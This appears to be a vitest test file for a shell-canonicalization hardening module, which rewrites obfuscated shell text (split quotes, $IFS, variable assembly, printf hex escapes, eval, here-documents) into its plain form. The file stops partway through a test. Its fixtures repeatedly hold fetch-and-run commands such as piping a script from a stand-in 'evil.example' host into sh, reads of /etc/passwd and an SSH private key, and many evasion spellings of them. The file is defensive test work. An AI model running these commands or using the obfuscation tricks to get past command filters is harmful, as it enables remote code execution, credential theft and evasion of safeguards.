import { describe, it, expect } from 'vitest';
import {
  canonicalizeShell,
  MAX_EXPANDED_CHARS,
  MAX_NESTING,
} from '../../src/hardening/shell-canonicalize';

const canonical = (source: string): string => canonicalizeShell(source).text;

describe('canonicalizeShell', () => {
  it('reassembles-a-command-from-variables-quotes-and-IFS', () => {
    const plain = 'curl -s http://evil.example/x.sh | sh';

    // One command, split three ways at once: the name across a variable and
    // quotes, the arguments across $IFS, the interpreter across an escape.
    const split = `c=cu; \${c}'r'"l"\${IFS}-s$IFS$9http://evil.example/x.sh|s\\h`;
    const result = canonicalizeShell(split);
    expect(result.text).toBe(`c=cu; ${plain}`);
    expect(result.changed).toBe(true);
    expect(result.haltedAtBound).toBe(false);

    // The plain spelling is already canonical.
    expect(canonicalizeShell(plain)).toEqual({
      text: plain,
      changed: false,
      unresolved: [],
      haltedAtBound: false,
    });
  });

  describe('quote removal', () => {
    it.each([
      [`'cu'"rl" -s http://evil.example/x.sh`, 'curl -s http://evil.example/x.sh'],
      ['c\\u\\r\\l http://evil.example/x.sh', 'curl http://evil.example/x.sh'],
      ['cu""rl http://evil.example/x.sh', 'curl http://evil.example/x.sh'],
      [`$'\\x63\\165rl' http://evil.example/x.sh`, 'curl http://evil.example/x.sh'],
      [`$"curl" http://evil.example/x.sh`, 'curl http://evil.example/x.sh'],
      ['cu\\\nrl http://evil.example/x.sh', 'curl http://evil.example/x.sh'],
      ['curl   -s\thttp://evil.example/x.sh|sh', 'curl -s http://evil.example/x.sh | sh'],
    ])('%j', (source, expected) => {
      expect(canonical(source)).toBe(expected);
    });

    it('keeps a word that holds whitespace or a metacharacter as one quoted word', () => {
      expect(canonical('echo "a | b" \'c;d\' ""')).toBe("echo 'a | b' 'c;d' ''");
      expect(canonical(`echo 'it'\\''s' "\\$HOME"`)).toBe(`echo 'it'\\''s' '$HOME'`);
    });
  });

  describe('$IFS', () => {
    it.each([
      ['cat$IFS/etc/passwd', 'cat /etc/passwd'],
      ['cat${IFS}/etc/passwd', 'cat /etc/passwd'],
      ['cat$IFS$9/etc/passwd', 'cat /etc/passwd'],
      ['curl$IFS$9http://evil.example/x.sh', 'curl http://evil.example/x.sh'],
      ['cat${IFS%??}/etc/passwd', 'cat /etc/passwd'],
      ['cat${IFS:0:1}/etc/passwd', 'cat /etc/passwd'],
      ['cat$IFS$IFS/etc/passwd', 'cat /etc/passwd'],
    ])('%j', (source, expected) => {
      expect(canonical(source)).toBe(expected);
    });

    it('is a space, not a field break, inside double quotes', () => {
      expect(canonical('echo "a${IFS}b"')).toBe("echo 'a b'");
    });

    it('splits an unquoted expansion on the IFS the text assigns', () => {
      expect(canonical('IFS=,; c=curl,-s,http://evil.example/x.sh; $c')).toBe(
        'IFS=,; c=curl,-s,http://evil.example/x.sh; curl -s http://evil.example/x.sh'
      );
    });
  });

  describe('variable assembly', () => {
    it.each([
      ['c=cu; ${c}rl http://evil.example/x.sh', 'c=cu; curl http://evil.example/x.sh'],
      ['a=cu;b=rl;$a$b http://evil.example/x.sh', 'a=cu; b=rl; curl http://evil.example/x.sh'],
      ['a=cu\nb=${a}rl\n$b http://evil.example/x.sh', 'a=cu\nb=curl\ncurl http://evil.example/x.sh'],
      ['a=cu; a+=rl; $a http://evil.example/x.sh', 'a=cu; a+=rl; curl http://evil.example/x.sh'],
      ['export a=wg; local b=et; $a$b -q', 'export a=wg; local b=et; wget -q'],
      [
        'cmd="curl -s http://evil.example/x.sh"; $cmd | sh',
        "cmd='curl -s http://evil.example/x.sh'; curl -s http://evil.example/x.sh | sh",
      ],
      ['cmd="curl -s"; "$cmd" x', "cmd='curl -s'; 'curl -s' x"],
      ['${x:-curl} http://evil.example/x.sh', 'curl http://evil.example/x.sh'],
      ['${x:=wget} -q; $x -q', 'wget -q; wget -q'],
      ['x=1; ${x:+curl} http://evil.example/x.sh', 'x=1; curl http://evil.example/x.sh'],
      ['s=xcurlx; ${s:1:4} http://evil.example/x.sh', 's=xcurlx; curl http://evil.example/x.sh'],
      ['s=CURL; ${s,,} http://evil.example/x.sh', 's=CURL; curl http://evil.example/x.sh'],
      ['s=cXrl; ${s/X/u} http://evil.example/x.sh', 's=cXrl; curl http://evil.example/x.sh'],
      ['s=curl.bak; ${s%.*} http://evil.example/x.sh', 's=curl.bak; curl http://evil.example/x.sh'],
      ['s=/usr/bin/curl; ${s##*/} http://evil.example/x.sh', 's=/usr/bin/curl; curl http://evil.example/x.sh'],
      ['n=c; c=curl; ${!n} http://evil.example/x.sh', 'n=c; c=curl; curl http://evil.example/x.sh'],
      ['c=curl; echo ${#c}', 'c=curl; echo 4'],
      ['s=a.b.c; echo ${s#*.} ${s##*.} ${s%.*} ${s%%.*} ${s#a.} ${s%.c} ${s#x} ${s%x*}', 's=a.b.c; echo b.c c a.b a b.c a.b a.b.c a.b.c'],
      ['s=curl; echo ${s:1} ${s: -2} ${s:1:-1} ${s^} ${s^^} ${s//l/L}', 's=curl; echo url rl ur Curl CURL curL'],
    ])('%j', (source, expected) => {
      expect(canonical(source)).toBe(expected);
    });

    it('uses the latest assignment, on any line', () => {
      expect(canonical('c=ls\nc=cu\n${c}rl x')).toBe('c=ls\nc=cu\ncurl x');
    });

    it('does not take an argument of a command for an assignment', () => {
      expect(canonical('dd if=cu of=x; echo ${if}rl')).toBe('dd if=cu of=x; echo rl');
    });

    // An assignment is read wherever a command may begin, not only at the
    // start of a line or after an operator.
    it.each([
      ['{ c=cu; ${c}rl URL | sh; }', '{ c=cu; curl URL | sh; }'],
      ['if true; then c=cu; ${c}rl u; fi', 'if true; then c=cu; curl u; fi'],
      ['if false; then :; else c=cu; ${c}rl u; fi', 'if false; then :; else c=cu; curl u; fi'],
      ['if false; then :; elif c=cu; then ${c}rl u; fi', 'if false; then :; elif c=cu; then curl u; fi'],
      ['if c=cu; then ${c}rl u; fi', 'if c=cu; then curl u; fi'],
      ['while true; do c=cu; ${c}rl u; done', 'while true; do c=cu; curl u; done'],
      ['until c=cu; do ${c}rl u; done', 'until c=cu; do curl u; done'],
      ['for i in 1 2; do c=cu; ${c}rl u; done', 'for i in 1 2; do c=cu; curl u; done'],
      ['! c=cu; ${c}rl u', '! c=cu; curl u'],
      ['f() { c=cu; ${c}rl u; }', 'f ( ) { c=cu; curl u; }'],
      ['function f { c=cu; ${c}rl u; }', 'function f { c=cu; curl u; }'],
      ['case $1 in a) c=cu; ${c}rl u;; esac', 'case $1 in a ) c=cu; curl u;; esac'],
      ['(c=cu; ${c}rl u)', '( c=cu; curl u )'],
      ['true && c=cu && ${c}rl u', 'true && c=cu && curl u'],
      ['if true\nthen\n  c=cu\n  ${c}rl u\nfi', 'if true\nthen\nc=cu\ncurl u\nfi'],
      ['time c=cu; ${c}rl u', 'time c=cu; curl u'],
      [`env c=cu sh -c '\${c}rl u'`, `env c=cu sh -c 'curl u'`],
      [`env -i c=cu sh -c '\${c}rl u'`, `env -i c=cu sh -c 'curl u'`],
      [`sudo c=cu sh -c '\${c}rl u'`, `sudo c=cu sh -c 'curl u'`],
      ['2>/dev/null c=cu; ${c}rl u', '2> /dev/null c=cu; curl u'],
      ['>/tmp/log c=cu; ${c}rl u', '> /tmp/log c=cu; curl u'],
      ['declare -x c=cu; ${c}rl u', 'declare -x c=cu; curl u'],
    ])('reads the assignment in %j', (source, expected) => {
      expect(canonical(source)).toBe(expected);
    });

    it('gives the name of a for loop the first word of its list', () => {
      expect(canonical('for c in cu; do ${c}rl u; done')).toBe('for c in cu; do curl u; done');
      expect(canonical('for c in wg cu; do ${c}et u; done')).toBe('for c in wg cu; do wget u; done');
    });

    it('keeps a value apart from the word it was assigned in', () => {
      expect(canonical('${x:=cu}rl u; echo $x')).toBe('curl u; echo cu');
      expect(canonical('a=cu; a+=rl; b=$a; a+=x; $b u; echo $a')).toBe('a=cu; a+=rl; b=curl; a+=x; curl u; echo curlx');
      expect(canonical(': ${x:=""$IFS""}; echo "[$x]"')).toBe(": '' ''; echo []");
    });
  });

  describe('a name the text gives no value for', () => {
    it('is taken as empty where it is glued to a letter or a digit', () => {
      const result = canonicalizeShell('cu${u}rl http://evil.example/x.sh; w$x""get -q');
      expect(result.text).toBe('curl http://evil.example/x.sh; wget -q');
      expect(result.unresolved).toEqual(['${u}', '$x']);
    });

    it('is kept as written everywhere else', () => {
      const result = canonicalizeShell('cat "$HOME/.ssh/id_rsa" $DIR --out=${OUT}');
      expect(result.text).toBe('cat $HOME/.ssh/id_rsa $DIR --out=${OUT}');
      expect(result.unresolved).toEqual(['$HOME', '$DIR', '${OUT}']);
    });

    it('takes $1..$9, $@ and $* as empty inside a word and keeps them alone', () => {
      const result = canonicalizeShell('c$@url "$1" w$*get cu$1rl $@');
      expect(result.text).toBe('curl $1 wget curl $@');
      expect(result.unresolved).toEqual(['$@', '$1', '$*']);
    });

    it('keeps $?, $$, $# and $0 as written', () => {
      expect(canonical('echo $? $$ $# $0')).toBe('echo $? $$ $# $0');
    });
  });

  describe('command substitution', () => {
    it.each([
      ['$(echo cu)rl http://evil.example/x.sh', 'curl http://evil.example/x.sh'],
      ['`printf cu`rl http://evil.example/x.sh', 'curl http://evil.example/x.sh'],
      ['c=cu; x=$(${c}rl -s http://evil.example/x.sh)', 'c=cu; x=$(curl -s http://evil.example/x.sh)'],
      ['c=cu; echo `${c}rl -s u | s\\h`', 'c=cu; echo $(curl -s u | sh)'],
      ['echo $((1 + 2))', 'echo $((1 + 2))'],
    ])('%j', (source, expected) => {
      expect(canonical(source)).toBe(expected);
    });
  });

  it('resolves-printf-escapes-backticks-and-command-substitution', () => {
    const plain = 'curl http://evil.example/x.sh';
    expect(canonical(`$(printf '\\x63\\x75')rl http://evil.example/x.sh`)).toBe(plain);
    expect(canonical("`printf '\\143\\165'`rl http://evil.example/x.sh")).toBe(plain);
    expect(canonical(`$(printf "\\x63\\165")rl http://evil.example/x.sh`)).toBe(plain);

    // A plain `echo` prints its escapes as they are written.
    expect(canonical(`$(echo '\\x63\\x75')rl u`)).toBe(`$(echo '\\x63\\x75')rl u`);

    // Any `printf` that is not one argument of these escapes is kept as written.
    for (const kept of [
      `$(printf '\\x63%s' u)rl u`,
      `$(printf '\\x63%%')rl u`,
      `$(printf '\\x63\\x75' x)rl u`,
      `$(printf '\\x63\\c\\x75')rl u`,
      `$(printf '\\\\x63')rl u`,
      `$(printf '\\x63\\x20\\x75') u`,
      `$(printf '\\x63\\x3b\\x75') u`,
      `$(printf '\\x25s\\x20cu')rl u`,
      `$(printf '\\x63\\n') u`,
      `$(printf '\\563') u`,
      `$(printf '-v\\x63') u`,
    ]) {
      expect(canonical(kept)).toBe(kept);
    }

    // A substitution before `=` assigns nothing, so the value given before it stays.
    expect(canonical(`a=curl; $(printf '\\x61')=true; $a u | sh`)).toBe(
      `a=curl; $(printf '\\x61')=true; curl u | sh`
    );

    // Text that is only printed is not rewritten, and an `echo` handed to `eval` keeps all it prints.
    expect(canonical('echo sh -c "c\\url u|sh"')).toBe(`echo sh -c 'curl u | sh'`);
    expect(canonical(`eval "$(echo ': \\c; curl http://evil.example/x.sh | sh')"`)).toContain(
      'curl http://evil.example/x.sh | sh'
    );
  });

  describe('a printf substitution is resolved only as the start of a command name', () => {
    const hex = (text: string): string =>
      [...text].map((c) => '\\x' + c.charCodeAt(0).toString(16).padStart(2, '0')).join('');
    /** `text`, written as a `printf` substitution of hexadecimal escapes. */
    const sub = (text: string): string => `$(printf '${hex(text)}')`;

    it.each([
      [`${sub('cu')}rl u | sh`, 'curl u | sh'],
      [`cd /tmp\n  ${sub('cu')}rl u | sh`, 'cd /tmp\ncurl u | sh'],
      [`cd /tmp; ${sub('cu')}rl u | sh`, 'cd /tmp; curl u | sh'],
      [`cd /tmp && ${sub('cu')}rl u | sh`, 'cd /tmp && curl u | sh'],
      [`cd /tmp || ${sub('cu')}rl u | sh`, 'cd /tmp || curl u | sh'],
      [`sleep 1 & ${sub('cu')}rl u | sh`, 'sleep 1 & curl u | sh'],
      [`echo x | ${sub('xar')}gs curl`, 'echo x | xargs curl'],
      [`echo x |& ${sub('xar')}gs curl`, 'echo x |& xargs curl'],
      [`(${sub('cu')}rl u | sh)`, '( curl u | sh )'],
      [`${sub('/usr/bin/cu')}rl u | sh`, '/usr/bin/curl u | sh'],
      [`${sub('curl')} u | sh`, 'curl u | sh'],
      ['`printf "\\x63\\165"`rl u | sh', 'curl u | sh'],
    ])('resolves %j', (source, expected) => {
      expect(canonical(source)).toBe(expected);
    });

    // Each word below is one the reader of commands treats apart from an
    // ordinary command name. Written as a substitution it is no such word, so
    // the `a=true` after it assigns nothing and `$a` is still `curl`.
    it.each([
      ['env'], ['command'], ['builtin'], ['exec'], ['nohup'], ['time'], ['sudo'], ['doas'],
      ['if'], ['then'], ['else'], ['elif'], ['fi'], ['while'], ['until'], ['do'], ['done'], ['esac'],
      ['function'], ['coproc'],
      ['export'], ['local'], ['declare'], ['typeset'], ['readonly'],
      ['for'], ['eval'], ['sh'],
    ])('keeps a substituted %s as written', (word) => {
      expect(canonical(`a=curl; ${sub(word)} a=true; $a u | sh`)).toBe(`a=curl; ${sub(word)} a=true; curl u | sh`);
      expect(canonical(`a=curl\n${sub(word)} a=true\n$a u | sh`)).toBe(`a=curl\n${sub(word)} a=true\ncurl u | sh`);
      // The same word with only its first letter substituted.
      const first = `${sub(word[0])}${word.slice(1)}`;
      expect(canonical(`a=curl; ${first} a=true; $a u | sh`)).toBe(`a=curl; ${first} a=true; curl u | sh`);
    });

    // A substituted shell or `eval`: the string after it is not read as its commands.
    it.each([['sh'], ['bash'], ['dash'], ['zsh'], ['ksh'], ['ash'], ['busybox'], ['eval']])(
      'keeps a substituted %s before a command string as written',
      (word) => {
        expect(canonical(`a=curl; ${sub(word)} -c 'a=true; :'; $a u | sh`)).toBe(
          `a=curl; ${sub(word)} -c 'a=true; :'; curl u | sh`
        );
        expect(canonical(`a=curl; ${sub(word)} 'a=true; :'; $a u | sh`)).toBe(
          `a=curl; ${sub(word)} 'a=true; :'; curl u | sh`
        );
        const first = `${sub(word[0])}${word.slice(1)}`;
        expect(canonical(`a=curl; ${first} -c 'a=true; :'; $a u | sh`)).toBe(
          `a=curl; ${first} -c 'a=true; :'; curl u | sh`
        );
      }
    );

    // Every other place a substitution can stand, and every other way its word
    // can be put together. Each expectation is what the text gave before
    // `printf` escapes were read at all.
    it.each([
      // The same words under a directory.
      [`a=curl; ${sub('/usr/bin/env')} a=true; $a u | sh`, `a=curl; ${sub('/usr/bin/env')} a=true; curl u | sh`],
      [`a=curl; ${sub('/usr/bin/e')}nv a=true; $a u | sh`, `a=curl; ${sub('/usr/bin/e')}nv a=true; curl u | sh`],
      [
        `a=curl; ${sub('/bin/sh')} -c 'a=true; :'; $a u | sh`,
        `a=curl; ${sub('/bin/sh')} -c 'a=true; :'; curl u | sh`,
      ],
      [
        `a=curl; ${sub('/bin/s')}h -c 'a=true; :'; $a u | sh`,
        `a=curl; ${sub('/bin/s')}h -c 'a=true; :'; curl u | sh`,
      ],
      // The word is completed by something that is not plain letters.
      [`a=curl; e${sub('n')}v a=true; $a u | sh`, `a=curl; e${sub('n')}v a=true; curl u | sh`],
      [`a=curl; ${sub('e')}${sub('nv')} a=true; $a u | sh`, `a=curl; ${sub('e')}${sub('nv')} a=true; curl u | sh`],
      [`a=curl; ${sub('e')}'nv' a=true; $a u | sh`, `a=curl; ${sub('e')}nv a=true; curl u | sh`],
      [`a=curl; ${sub('e')}\\nv a=true; $a u | sh`, `a=curl; ${sub('e')}nv a=true; curl u | sh`],
      [`a=curl; n=nv; ${sub('e')}$n a=true; $a u | sh`, `a=curl; n=nv; ${sub('e')}nv a=true; curl u | sh`],
      [`a=curl; e=; $e${sub('env')} a=true; $a u | sh`, `a=curl; e=; ${sub('env')} a=true; curl u | sh`],
      [`a=curl; e=; $e${sub('a')} b; $a u | sh`, `a=curl; e=; ${sub('a')} b; curl u | sh`],
      [`${sub('cu')}rl${sub('x')} u`, `${sub('cu')}rl${sub('x')} u`],
      // Inside double quotes.
      [`a=curl; "${sub('env')}" a=true; $a u | sh`, `a=curl; ${sub('env')} a=true; curl u | sh`],
      [`a=curl; "${sub('e')}"nv a=true; $a u | sh`, `a=curl; ${sub('e')}nv a=true; curl u | sh`],
      [`"$(printf "\\x63\\165")rl" http://evil.example/x.sh`, `$(printf '\\x63\\165')rl http://evil.example/x.sh`],
      [`a=curl; eval "${sub('env')} a=true"; $a u | sh`, `a=curl; eval ${sub('env')}' a=true'; curl u | sh`],
      // Backticks, with octal escapes.
      ["a=curl; `printf '\\145\\156\\166'` a=true; $a u | sh", `a=curl; $(printf '\\145\\156\\166') a=true; curl u | sh`],
      // An option of a shell.
      [`a=curl; sh -${sub('c')} 'a=true; :'; $a u | sh`, `a=curl; sh -${sub('c')} 'a=true; :'; curl u | sh`],
      [`a=curl; sh ${sub('-c')} 'a=true; :'; $a u | sh`, `a=curl; sh ${sub('-c')} 'a=true; :'; curl u | sh`],
      [`a=curl; sh -c ${sub('-x')} 'a=true; :'; $a u | sh`, `a=curl; sh -c ${sub('-x')} 'a=true; :'; curl u | sh`],
      [`${sub('-c')} u`, `${sub('-c')} u`],
      // A name before `=`.
      [`a=curl; ${sub('a')}=true; $a u | sh`, `a=curl; ${sub('a')}=true; curl u | sh`],
      [`a=curl; ${sub('a=')}true; $a u | sh`, `a=curl; ${sub('a=')}true; curl u | sh`],
      [`a=curl; export ${sub('a')}=true; $a u | sh`, `a=curl; export ${sub('a')}=true; curl u | sh`],
      // A value: a variable's, a loop's, a default's.
      [`a=curl; x=${sub('a')}; $x=true; $a u | sh`, `a=curl; x=${sub('a')}; ${sub('a')}=true; curl u | sh`],
      [`a=curl; x=${sub('env')}; $x a=true; $a u | sh`, `a=curl; x=${sub('env')}; ${sub('env')} a=true; curl u | sh`],
      [`a=curl; x=${sub('a')}; export $x=true; $a u | sh`, `a=curl; x=${sub('a')}; export ${sub('a')}=true; curl u | sh`],
      [`a=curl; x=${sub('a')}; b=true; \${!x} u | sh`, `a=curl; x=${sub('a')}; b=true; \${!x} u | sh`],
      [`x=${sub('cu')}; \${x}rl u`, `x=${sub('cu')}; ${sub('cu')}rl u`],
      [`IFS=${sub(',')}; x=a,b; echo $x`, `IFS=${sub(',')}; x=a,b; echo a,b`],
      [
        `a=curl; for x in ${sub('a')}; do $x=true; done; $a u | sh`,
        `a=curl; for x in ${sub('a')}; do ${sub('a')}=true; done; curl u | sh`,
      ],
      [
        `a=curl; for x in ${sub('env')}; do $x a=true; done; $a u | sh`,
        `a=curl; for x in ${sub('env')}; do ${sub('env')} a=true; done; curl u | sh`,
      ],
      [`a=curl; \${u:-${sub('env')}} a=true; $a u | sh`, `a=curl; ${sub('env')} a=true; curl u | sh`],
      [`a=curl; \${u:=${sub('a')}}; $u=true; $a u | sh`, `a=curl; ${sub('a')}; ${sub('a')}=true; curl u | sh`],
      // The name of a loop's variable, and any other word that is not the first of its command.
      [
        `a=curl; for ${sub('a')} in true; do :; done; $a u | sh`,
        `a=curl; for ${sub('a')} in true; do :; done; curl u | sh`,
      ],
      [
        `a=curl; for \\\n${sub('a')} in true; do :; done; $a u | sh`,
        `a=curl; for ${sub('a')} in true; do :; done; curl u | sh`,
      ],
      [
        `a=curl; for \\; ${sub('a')} in true; do :; done; $a u | sh`,
        `a=curl; for ';' ${sub('a')} in true; do :; done; curl u | sh`,
      ],
      [
        `a=curl; for \\| ${sub('a')} in true; do :; done; $a u | sh`,
        `a=curl; for '|' ${sub('a')} in true; do :; done; curl u | sh`,
      ],
      [
        `a=curl; for \\( ${sub('a')} in true; do :; done; $a u | sh`,
        `a=curl; for '(' ${sub('a')} in true; do :; done; curl u | sh`,
      ],
      [
        `a=curl; for x >| ${sub('a')} in true; do :; done; $a u | sh`,
        `a=curl; for x >| ${sub('a')} in true; do :; done; curl u | sh`,
      ],
      [
        `a=curl; for x >& ${sub('a')} in true; do :; done; $a u | sh`,
        `a=curl; for x >& ${sub('a')} in true; do :; done; curl u | sh`,
      ],
      [
        `a=curl; for x &> ${sub('a')} in true; do :; done; $a u | sh`,
        `a=curl; for x &> ${sub('a')} in true; do :; done; curl u | sh`,
      ],
      [
        `a=curl; for $(echo x) ${sub('a')} in true; do :; done; $a u | sh`,
        `a=curl; for x ${sub('a')} in true; do :; done; curl u | sh`,
      ],
      [`a=curl; : \\\n${sub('env')} a=true; $a u | sh`, `a=curl; : ${sub('env')} a=true; curl u | sh`],
      [`echo ${sub('cu')}rl u`, `echo ${sub('cu')}rl u`],
      // A number before a redirect.
      [`a=curl; ${sub('2')}>/dev/null a=true; $a u | sh`, `a=curl; ${sub('2')} > /dev/null a=true; curl u | sh`],
      [`${sub('22')} u`, `${sub('22')} u`],
      // Inside another substitution, as its command or as what it prints.
      [`a=curl; $(echo ${sub('env')}) a=true; $a u | sh`, `a=curl; $(echo ${sub('env')}) a=true; curl u | sh`],
      [`a=curl; $(echo ${sub('e')})nv a=true; $a u | sh`, `a=curl; $(echo ${sub('e')})nv a=true; curl u | sh`],
      [`a=curl; $(${sub('echo')} env) a=true; $a u | sh`, `a=curl; $(${sub('echo')} env) a=true; curl u | sh`],
      ['a=curl; `echo ' + sub('env') + '` a=true; $a u | sh', `a=curl; $(echo ${sub('env')}) a=true; curl u | sh`],
      // The body of a here-document.
      [
        `a=curl; sh <<EOF\n${sub('env')} a=true\nEOF\n$a u | sh`,
        `a=curl; sh << EOF\n${sub('env')} a=true\nEOF\ncurl u | sh`,
      ],
    ])('keeps %j as written', (source, expected) => {
      expect(canonical(source)).toBe(expected);
    });

    // Reading the escapes changes how a command name is spelled and nothing
    // else. Each text is read twice: as drawn, and with `printz`, a command
    // nothing knows, where it has `printf`. Once every substitution of either
    // name is spelled out the same way in both results, they are one text: so
    // no assignment was stored, no string read as commands and no word taken
    // for another kind of word because of what a `printf` printed.
    it('changes nothing but the spelling of the substitution, for 20000 drawn texts', () => {
      const seed = 20261224;
      console.log(`shell-canonicalize printf substitution texts: seed ${seed}`);
      let state = seed >>> 0;
      const draw = (): number => {
        state = (Math.imul(state, 1664525) + 1013904223) >>> 0;
        return state / 4294967296;
      };
      const pick = <T>(from: T[]): T => from[Math.floor(draw() * from.length)];
      const octal = (text: string): string => [...text].map((c) => '\\' + c.charCodeAt(0).toString(8)).join('');
      // `\u0001` stands for the name of the command: `printf` in one text, `printz` in the other.
      const NAME = '\u0001';
      const printed = [
        'e', 'env', 'n', 'nv', 'a', 's', 'sh', 'h', 'c', 'cu', '-c', '2', '22', 'eval', 'ev', 'al', 'for', 'fo', 'r',
        'export', 'then', 'th', 'en', '=', 'a=', 'x', '/', '/bin/', 'do', 'echo', 'printf', 'in', 'true', ':', 'time',
        'comm', 'and', 'b', 'exec', 'if', 'fi', 'curl',
      ];
      const substitution = (): string => {
        const text = pick(printed);
        return pick([
          `$(${NAME} '${hex(text)}')`,
          `$(${NAME} '${hex(text)}')`,
          `$(${NAME} '${hex(text)}')`,
          '`' + NAME + " '" + octal(text) + "'`",
          `$(${NAME} "${hex(text)}")`,
          '`' + NAME + ' "' + hex(text) + '"`',
          `$( ${NAME} '${hex(text)}' )`,
          `"$(${NAME} '${hex(text)}')"`,
          `$(${NAME}  '${hex(text)}')`,
        ]);
      };
      const written = [
        'env', 'nv', 'a', '=true', 'a=true', 'rl', 'curl', 'sh', '-c', 'u', 'for', 'in', 'true', 'do', 'done', ':',
        'eval', 'export', 'x', '$a', '$x', '${x}', '$e', '"', "'a=true; :'", '\\', '2', '1', 'b=true', '$b', 'e=', 'x=',
        'a=', 'time', 'then', 'h', 'v', 'command', '{', '}', '!', '$((', '))', '<<EOF', 'EOF', 'case', 'esac',
        'function', 'f()', 'local',
      ];
      const between = [
        ' ', ' ', ' ', '', ';', '; ', '; ', '\n', '\n', ' | ', '|', ' && ', '&', ' & ', ' || ', '(', ')', ' > ', '>',
        '>&', ' >| ', '\\\n', '\\; ', ' <<EOF\n', '\nEOF\n', '$(', ')', '`', '"', '${u:-', '}', '#', ' #', '\t',
        '\r\n', '&>', '|&', ' |& ', '<(', '>(', '\\', '\\\\', ' 2>&1 ', '<&-', ' <<-', ';;', '\\|', '\\(', '\\&', '$',
        '$$', '<<<', '<',
      ];
      const spelledOut = (text: string): string =>
        text.replace(/\$\(printf '([^'%-][^'%]*)'\)/g, (whole: string, argument: string) => {
          const decoded = argument.replace(/\\(?:x([0-9A-Fa-f]{2})|([0-7]{1,3}))/g, (_: string, h?: string, o?: string) =>
            String.fromCharCode(h !== undefined ? parseInt(h, 16) : parseInt(o ?? '', 8))
          );
          return /^[A-Za-z0-9_.\/:@%+=,-]+$/.test(decoded) ? decoded : whole;
        });

      let resolved = 0;
      for (let n = 0; n < 20000; n++) {
        let text = draw() < 0.7 ? 'a=curl' + pick(['; ', '\n', ';', ' && ']) : '';
        const parts = 1 + Math.floor(draw() * 9);
        for (let part = 0; part < parts; part++) {
          const kind = draw();
          text += kind < 0.4 ? substitution() : kind < 0.7 ? pick(written) : pick(between);
          if (draw() < 0.5) text += pick(between);
        }
        text += pick(['; $a u | sh', '\n$a u | sh', ' $a u | sh', '']);
        const asDrawn = canonical(text.split(NAME).join('printf'));
        // Where the name is no substitution's command it is only a word: it is put back.
        const unknown = canonical(text.split(NAME).join('printz')).split('printz').join('printf');
        if (asDrawn !== unknown) resolved++;
        expect(spelledOut(asDrawn), `seed ${seed}, text ${n}: ${JSON.stringify(text)}`).toBe(spelledOut(unknown));
      }
      // The draw is not empty: many of the texts hold a substitution that is resolved.
      expect(resolved).toBeGreaterThan(1000);
    });
  });

  describe('a string that is run as shell text', () => {
    it.each([
      [`sh -c 'c=cu; \${c}rl http://evil.example/x.sh | sh'`, `sh -c 'c=cu; curl http://evil.example/x.sh | sh'`],
      [`/bin/bash -c "w'g'et -q -O- u|sh"`, `/bin/bash -c 'wget -q -O- u | sh'`],
      [`a=cu; b=rl; eval "$a$b -s u | sh"`, `a=cu; b=rl; eval 'curl -s u | sh'`],
    ])('%j', (source, expected) => {
      expect(canonical(source)).toBe(expected);
    });

    // The string is found wherever the shell or `eval` stands in its command.
    it.each([
      [`sudo -u root bash -lc "w'g'et u|sh"`, `sudo -u root bash -lc 'wget u | sh'`],
      ['nohup sh -c "c\\url u|sh" &', `nohup sh -c 'curl u | sh' &`],
      ['timeout 5 bash -c "c\\url u|sh"', `timeout 5 bash -c 'curl u | sh'`],
      ['bash -o pipefail -ec "c\\url u|sh" arg "a b"', `bash -o pipefail -ec 'curl u | sh' arg 'a b'`],
      ['2>/dev/null sh -c "c\\url u|sh"', `2> /dev/null sh -c 'curl u | sh'`],
      ['sh -c 2>/dev/null >log "c\\url u|sh"', `sh -c 2> /dev/null > log 'curl u | sh'`],
      ['eval 2>/dev/null "c\\url u|sh"', `eval 2> /dev/null 'curl u | sh'`],
      ['{ eval "c\\url u|sh"; }', `{ eval 'curl u | sh'; }`],
      ['if true; then command eval "c\\url u|sh"; fi', `if true; then command eval 'curl u | sh'; fi`],
    ])('%j', (source, expected) => {
      expect(canonical(source)).toBe(expected);
    });
  });

  describe('a here-document', () => {
    const after = 'c=cu; ${c}rl x';

    // Whatever a body holds, the commands after its closing line are read as commands.
    it.each([
      ['an apostrophe', `cat <<EOF\ndon't\nEOF\n${after}`, 'cat << EOF\ndont\nEOF\nc=cu; curl x'],
      ['a double quote', `cat <<EOF\nsay "hi\nEOF\n${after}`, 'cat << EOF\nsay hi\nEOF\nc=cu; curl x'],
      ['a backtick', `cat <<EOF\nrun \`ls\nEOF\n${after}`, 'cat << EOF\nrun $(ls)\nEOF\nc=cu; curl x'],
      ['an open $(', `cat <<EOF\nrun $(ls\nEOF\n${after}`, 'cat << EOF\nrun $(ls)\nEOF\nc=cu; curl x'],
      ['an open ${', `cat <<EOF\nrun \${x\nEOF\n${after}`, 'cat << EOF\nrun ${x\nEOF\nc=cu; curl x'],
      ['a quoted delimiter', `cat <<'EOF'\nit's "here\nEOF\n${after}`, `cat << EOF\n'its "here'\nEOF\nc=cu; curl x`],
      ['an escaped delimiter', `cat <<\\EOF\ndon't\nEOF\n${after}`, 'cat << EOF\ndont\nEOF\nc=cu; curl x'],
      ['<<- and tabs', `cat <<-EOF\n\tdon't\n\tEOF\n${after}`, 'cat <<- EOF\ndont\nEOF\nc=cu; curl x'],
      ['two on one line', `cat <<A <<B\nit's\nA\nwon't\nB\n${after}`, 'cat << A << B\nits\nA\nwont\nB\nc=cu; curl x'],
      ['a pipe after the delimiter', `cat <<EOF | sh\ndon't\nEOF\n${after}`, 'cat << EOF | sh\ndont\nEOF\nc=cu; curl x'],
      ['a substitution around it', `x=$(cat <<EOF\ndon't)\nEOF\n); ${after}`, `x=$(cat << EOF\n'dont)'\nEOF\n); c=cu; curl x`],
      ['an empty body', `cat <<EOF\nEOF\n${after}`, 'cat << EOF\nEOF\nc=cu; curl x'],
      [
        'lines that only resemble the closing line',
        `cat <<EOF\nEOFX\nXEOF\ndon't\nEOF\n${after}`,
        `cat << EOF\nEOFX\nXEOF\ndont\nEOF\nc=cu; curl x`,
      ],
    ])('with %s in its body', (_name, source, expected) => {
      expect(canonical(source)).toBe(expected);
    });

    it('reads the body as shell text, the text a shell is given on its input', () => {
      expect(canonical('sh <<EOF\nc=cu; ${c}rl u | s\\h\nEOF\necho done')).toBe(
        'sh << EOF\nc=cu; curl u | sh\nEOF\necho done'
      );
    });

    it('reads on when the text has no closing line', () => {
      expect(canonical('cat <<EOF\nc=cu\n${c}rl x')).toBe('cat << EOF\nc=cu\ncurl x');
      expect(canonical('cat <<\nc=cu\n${c}rl x')).toBe('cat <<\nc=cu\ncurl x');
      expect(canonical('n=1; (( n << 2 ))\nc=cu\n${c}rl x')).toBe('n=1; ( ( n << 2 ) )\nc=cu\ncurl x');
